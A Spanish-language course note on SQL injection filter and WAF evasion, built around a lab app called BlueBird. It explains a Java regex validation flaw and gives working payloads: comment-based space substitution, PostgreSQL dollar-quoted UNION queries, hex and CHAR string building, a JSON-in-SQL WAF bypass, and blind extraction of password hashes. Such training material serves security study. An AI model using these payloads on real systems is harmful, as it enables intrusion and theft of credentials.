---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "Explotar SQLi a pesar de los filtros: el fallo del RegEx de BlueBird, sustitución de espacios y comillas, y la sintaxis que un WAF no sabe parsear"
Fecha de actualización: 2026-12-10
Nota previa: "[[04 - Búsqueda de errores SQL en los logs]]"
Nota siguiente: "[[06 - SQL Injection basada en errores]]"
Area: "[[SQLi Avanzado.base|SQLi Avanzado]]"
---
La habilidad que de verdad separa al profesional en 2026 es **explotar SQLi a pesar de los filtros**: allowlists de caracteres, bloqueo de comillas o espacios, WAFs. Esta nota trabaja el caso concreto de `BlueBird`; la metodología completa de evasión —niveles del CRS, cómo se escribe un *tamper*, confusión de `Content-Type`— vive en [[02 - Evasión de filtros y WAF a fondo]], y la cara automatizada en [[06 - Bypass de protecciones web con SQLMap|los tamper scripts de SQLMap]].

# Analizar el filtro (y su fallo)

El endpoint `/find-user` aplica este filtro antes de concatenar la entrada `u` en `... LIKE '%<u>%'`:

```java
Pattern p = Pattern.compile("'|(.*'.*'.*)");
if (!u.toLowerCase().contains(" ") && !p.matcher(u).matches()) { /* ejecuta la query */ }
```

Bloquea **espacios** y el patrón de comillas. Pero hay un fallo clásico de Java: <mark style="background: #FF5582A6;">`Matcher.matches()` exige que el patrón case con la cadena **entera**</mark>, no con una parte (eso sería `find()`). El desarrollador asumió mal: el patrón `'|(.*'.*'.*)` solo bloquea una cadena que sea *exactamente* una comilla, o que tenga *dos* comillas. <mark style="background: #FFB86CA6;">Una entrada con **una sola** comilla en medio (`a'--`) no casa el patrón completo y pasa</mark>.

> [!important]+
> Este `matches()` vs `find()` es un bug de validación de los más frecuentes en Java, y la razón por la que leer el código paga: un filtro que **parece** bloquear comillas en realidad solo bloquea dos patrones muy concretos. El equivalente en otros lenguajes: en PHP, `preg_match` sin anclas (`^...$`) hace *find*, no *match* — el error simétrico, filtrar de más o de menos según dónde estén las anclas.

# Bypass de espacios: comentarios `/**/`

`a'--` se inyecta, pero `' and 1=1--` falla por el espacio. <mark style="background: #ADCCFFA6;">Los comentarios en línea `/**/` sustituyen a los espacios</mark>: el motor los interpreta como separador. Payload: `'/**/and/**/1=1--`. Funciona.

El catálogo de sustitutos de espacio, por si `/**/` también está filtrado:

| Byte | Carácter | Dónde funciona |
| - | - | - |
| `%20` | espacio | el obvio, si no está filtrado |
| `/**/` | comentario vacío | MySQL, PostgreSQL, MSSQL |
| `%09` | tab | casi universal |
| `%0a` `%0d` | newline / CR | casi universal; útil porque muchos filtros solo miran `%20` |
| `%0c` `%0b` | form-feed / vtab | MySQL |
| `%a0` | espacio no-break | MySQL en ciertos *charset* |
| `()` | paréntesis | `OR(1)=(1)` elimina la necesidad de espacios |

# Bypass de comillas: dollar quoting `$$`

Para un `UNION` necesitamos cadenas literales, normalmente entre comillas. <mark style="background: #8000E1A6;">PostgreSQL permite delimitar cadenas con `$$` en lugar de comillas</mark> (`$$texto$$` ≡ `'texto'`), esquivando el filtro. El `UNION` (tras hallar 6 columnas leyendo los logs) queda:

```sql
'/**/union/**/select/**/$$1$$,$$2$$,$$3$$,$$4$$,$$5$$,$$6$$--
```

Cuando el motor no es PostgreSQL y las comillas están filtradas, la alternativa universal es **construir las cadenas sin comillas**:

```sql
-- MySQL: hex, se interpreta como cadena
UNION SELECT 0x61646d696e           -- 'admin'
-- MySQL/MSSQL/PostgreSQL: a partir de códigos de carácter
UNION SELECT CHAR(97,100,109,105,110)        -- MySQL/MSSQL
UNION SELECT CHR(97)||CHR(100)||CHR(109)     -- PostgreSQL/Oracle
```

# Arsenal general de evasión (resumen)

El caso de BlueBird usa técnicas de PostgreSQL, pero el repertorio es amplio y portable:

| Filtro que bloquea | Técnicas de bypass |
| ------------------ | ------------------ |
| **Espacios** | `/**/`, `%0a`, `%09`, `%0c`, `+`, paréntesis `(...)` |
| **Comillas** (`'`/`"`) | `$$...$$` (PG), `CHAR()`/`CHR()`, hex `0x...` (MySQL), contexto numérico |
| **Keywords** (`UNION`, `SELECT`) | Case mixto (`UnIoN`), `UN/**/ION`, `/*!50000UNION*/` (MySQL), doble palabra (`UNIUNIONON` si el filtro borra una vez) |
| **`=`** | `LIKE`, `BETWEEN`, `IN`, `<>` negado |
| **Coma** | `JOIN` en `UNION`, `OFFSET..FETCH`, `LIMIT N OFFSET M` |
| **Carácter genérico** | URL-encoding, double URL-encoding (`%2527`), Unicode, `/**/` intercalado |

<mark style="background: #FFB8EBA6;">El truco de la "doble palabra" (`UNIUNIONON`) merece una nota</mark>: solo funciona contra un filtro que elimina la keyword **una vez** y no vuelve a pasar; tras borrar el `UNION` interno, los trozos `UNI`+`ON` se recomponen en `UNION`. Es inútil contra un filtro que repite el reemplazo o que rechaza en lugar de limpiar — distinguir "el filtro borra" de "el filtro rechaza" es el primer diagnóstico.

> [!important]+
> La metodología: <mark style="background: #FF5582A6;">identifica qué bloquea el filtro (leyendo el código en white-box, o por prueba/error en caja negra), y sustituye cada elemento prohibido por un equivalente</mark>. Los [[04 - Búsqueda de errores SQL en los logs|logs SQL]] o el [[03 - Live-debugging de aplicaciones Java|debugger]] muestran exactamente cómo queda el payload tras el filtro, lo que acelera el ajuste. El repertorio completo, incluida la evasión de WAF perimetral, está en [[02 - Evasión de filtros y WAF a fondo]].

# Evasión de WAF: la sintaxis que su parser no contempla

Las técnicas anteriores burlan filtros de **aplicación**; contra un **WAF** comercial hace falta algo que su motor no sepa parsear. La técnica de referencia la publicó <mark style="background: #ADCCFFA6;">Team82 (Claroty) en 2022: los WAFs no interpretaban la sintaxis JSON dentro de SQL, mientras que los DBMS modernos (MySQL ≥5.7, PostgreSQL, MSSQL, SQLite) sí soportan operadores JSON</mark>. Incrustar JSON rompe el parser del WAF y la query llega intacta a la base de datos:

```sql
1' OR JSON_EXTRACT('{"a":1}','$.a')=1-- -
```

> [!warning]+ Vigencia en 2026
> <mark style="background: #FFB8EBA6;">Tras la publicación, los grandes WAFs parchearon</mark> (el CRS añadió una regla específica de SQL-en-JSON en febrero de 2023), así que no esperes que funcione contra un WAF actualizado. Sigue viva contra WAFs desactualizados, reglas a medida y motores menos comunes. Es el ejemplo perfecto de la regla de 2026: <mark style="background: #8000E1A6;">contra un WAF con firmas no ofusques el payload conocido —usa una sintaxis que su parser no contemple</mark>. El porqué (cómo funciona `libinjection`, por qué un catálogo siempre va por detrás) está en [[09 - Mitigación de SQL Injection|la nota de mitigación]].

# Optimización: un carácter por petición (blind)

Si solo tuviéramos blind SQLi, en lugar de los [[05 - Optimización de la extracción|7 peticiones por carácter]] habituales, este endpoint permite **un carácter por petición**. El truco: hacer que el `id` buscado sea el valor ASCII del carácter objetivo, de modo que la respuesta (qué usuario aparece) revela el carácter:

```sql
'/**/AND/**/id=(SELECT/**/ASCII(SUBSTRING(password,1,1))/**/FROM/**/users/**/WHERE/**/username=$$itsmaria$$)--
```

Aparece el usuario con `id=36` → carácter `$` (los hashes son bcrypt `$2b$12$...`). <mark style="background: #FFB86CA6;">Aprovechar la estructura concreta de la app para extraer más por petición es una optimización que ninguna herramienta genérica encuentra</mark> —pura ventaja del enfoque manual, y una variante del "canal de más de dos estados" de [[05 - Optimización de la extracción]]—.

> [!warning]+
> Regla de oro al desarrollar exploits: <mark style="background: #8000E1A6;">prueba y desarrolla localmente</mark> (réplica del objetivo) antes de lanzar contra producción. Idealmente, cambiar IP/puerto debería ser el único ajuste. Y escribe un pequeño script que codifique el payload automáticamente (sustituir espacios y comillas) —tener la herramienta lista evita errores manuales en cada intento—.

Cuando la aplicación devuelve los errores de la base de datos, hay una técnica in-band aún más directa que el blind: [[06 - SQL Injection basada en errores]].

> [!info]+ Fuentes
> - [Oracle — `Matcher.matches()` vs `find()`](https://docs.oracle.com/en/java/javase/17/docs/api/java.base/java/util/regex/Matcher.html) (el origen del fallo del filtro)
> - [Claroty Team82 — SQL injection WAF bypass con JSON](https://claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf) · [respuesta del CRS](https://coreruleset.org/20230222/sql-injection-via-json-and-crs/)
> - [PortSwigger — SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet) (sustitutos de espacio, `CHAR`/`CHR`, hex)
